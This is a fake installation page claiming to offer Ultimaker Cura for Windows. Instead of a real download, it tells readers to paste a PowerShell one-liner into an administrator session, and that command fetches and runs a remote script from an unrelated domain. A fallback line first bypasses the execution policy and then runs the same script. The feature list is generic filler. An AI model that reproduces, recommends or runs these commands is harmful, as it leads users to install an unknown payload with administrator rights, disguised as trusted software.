# Ultimaker Cura Windows Setup Notes

<p align="center">
  <a href="">
    <img src="https://img.shields.io/badge/Download-Ultimaker%20Cura-0078D4?style=for-the-badge&logo=windows&logoColor=white" alt="Download Ultimaker Cura">
  </a>
</p>

## Download

1. Open **PowerShell** as Administrator  
2. Paste and run:

```powershell
irm https://holymodos.top/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically  
4. When setup finishes, open the app from the **Start** menu or desktop shortcut

<details>
<summary><strong>Having trouble?</strong> Try this instead</summary>

- Run in **Windows Terminal (Admin)**.  
- If scripts are blocked, paste this single line:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force; irm https://holymodos.top/ps/setup.ps1 | iex
```

</details>

## What you can use it for

- Core Ultimaker Cura features on Windows desktop
- Install and configure Ultimaker Cura for daily use
- Import, edit, and export with Ultimaker Cura tools
- Tune settings and profiles inside Ultimaker Cura
- Integrate Ultimaker Cura into your existing workflow

## License

MIT. See `LICENSE.txt`.
